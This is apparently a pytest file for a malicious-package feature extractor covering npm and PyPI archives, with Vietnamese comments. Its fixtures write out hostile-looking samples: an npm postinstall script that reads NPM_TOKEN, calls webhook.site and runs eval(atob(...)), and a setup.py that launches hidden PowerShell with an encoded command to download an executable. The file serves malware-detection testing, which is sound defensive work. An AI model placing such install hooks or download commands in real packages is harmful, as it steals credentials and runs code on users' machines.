"""Kiem tra trich dac trung bang goi gia tao trong bo nho (khong dung ma doc that)."""

import base64
import io
import json
import tarfile
import zipfile

from kltn.data.archive import read_archive_bytes
from kltn.features.extractor import extract_features, shannon_entropy
from kltn.features.schema import FEATURE_GROUPS, FEATURE_NAMES


def tgz(files: dict[str, str]) -> bytes:
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w:gz") as tar:
        for name, text in files.items():
            data = text.encode()
            info = tarfile.TarInfo(name)
            info.size = len(data)
            tar.addfile(info, io.BytesIO(data))
    return buf.getvalue()


def zipped(files: dict[str, str]) -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as zf:
        for name, text in files.items():
            zf.writestr(name, text)
    return buf.getvalue()


def run(data: bytes, eco: str):
    return extract_features(read_archive_bytes(data, "x"), eco)


def test_npm_install_hook_and_behaviors_with_evidence():
    pkg = {"name": "x", "description": "", "scripts": {"postinstall": "node lib/i.js"},
           "dependencies": {"a": "1"}}
    code = ("const cp = require('child_process');\n"
            "const t = process.env.NPM_TOKEN;\n"
            "require('https').get('https://webhook.site/abc');\n"
            "eval(atob(payload));\n")
    res = run(tgz({"package/package.json": json.dumps(pkg), "package/lib/i.js": code}), "npm")
    f = res.features
    assert f["has_install_script"] == 1 and f["install_script_runs_file"] == 1
    assert f["n_process_exec"] >= 1 and f["n_env_access"] == 1
    assert f["n_network"] >= 1 and f["n_suspicious_hosts"] == 1 and f["n_urls"] == 1
    assert f["n_dynamic_eval"] >= 1 and f["n_decode_calls"] >= 1
    assert f["has_description"] == 0 and f["n_dependencies"] == 1
    ev = {(e["feature"], e["path"], e["line"]) for e in res.evidence}
    assert ("n_env_access", "lib/i.js", 2) in ev


def test_pypi_setup_py_with_encoded_powershell_is_decoded():
    # chuoi gia, chi de kiem tra giai ma UTF-16LE (dang tham so -EncodedCommand)
    cmd = "Invoke-WebRequest -Uri https://example.invalid/a.exe -OutFile a.exe"
    enc = base64.b64encode(cmd.encode("utf-16-le")).decode()
    setup = ("import subprocess, os\n"
             f"subprocess.Popen('powershell -WindowStyle Hidden -EncodedCommand {enc}')\n"
             "from distutils.core import setup\nsetup(name='x', packages=['missing'])\n")
    data = zipped({"2023-01-01-x-v1/package_info-x-1.json": "{}",
                   "2023-01-01-x-v1/x-1/setup.py": setup,
                   "2023-01-01-x-v1/x-1/PKG-INFO": "Metadata-Version: 2.1\nName: x\nSummary: t\n"})
    f = run(data, "pypi").features
    assert f["has_setup_py"] == 1 and f["setup_py_dangerous_calls"] >= 2
    assert f["n_long_base64"] == 1 and f["n_decoded_suspicious"] == 1
    assert f["py_files_outside_setup"] == 0 and f["has_description"] == 1


def test_benign_like_package_has_low_risk_features():
    pkg = {"name": "y", "description": "utils", "license": "MIT",
           "repository": "github:a/y", "scripts": {"test": "jest"}}
    res = run(tgz({"package/package.json": json.dumps(pkg),
                   "package/index.js": "module.exports = (a, b) => a + b;\n"}), "npm")
    f = res.features
    assert f["has_install_script"] == 0 and f["n_process_exec"] == 0
    assert f["n_network"] == 0 and f["has_repository"] == 1
    assert not any(res.flags.values())


def test_empty_archive_is_flagged():
    res = run(zipped({"2023-x/": ""}), "pypi")
    assert res.flags["empty_archive"] and res.features["n_files"] == 0


def test_no_label_or_dataset_metadata_leaks_into_evidence():
    data = zipped({"2023-01-01-x-v1/package_info-x-1.json": '{"category": "malicious_intent"}',
                   "2023-01-01-x-v1/x-1/setup.py": "import os\nos.system('id')\n"})
    res = run(data, "pypi")
    assert all("package_info" not in p for p in res.files_scanned)
    assert all("malicious" not in json.dumps(e) for e in res.evidence)
    assert all("2023-01-01" not in e["path"] for e in res.evidence)


def test_schema_groups_cover_all_features_once():
    assert len(FEATURE_NAMES) == len(set(FEATURE_NAMES))
    assert "has_repository" in FEATURE_GROUPS["selection_biased"]
    assert shannon_entropy("aaaa") == 0.0 and shannon_entropy("ab") == 1.0


def test_unclosed_quote_with_many_backslashes_is_fast():
    import time

    start = time.time()
    run(zipped({"p-1/a.js": "var s = '" + "\\\\" * 5000 + "\n"}), "npm")
    assert time.time() - start < 2


def test_regex_compile_and_method_exec_are_not_dynamic_eval():
    code = "import re\nP = re.compile(r'a+')\nm = /x/.exec(s)\n"
    res = run(zipped({"p-1/p/__init__.py": code, "p-1/setup.py": "x = 1\n"}), "pypi")
    assert res.features["n_dynamic_eval"] == 0
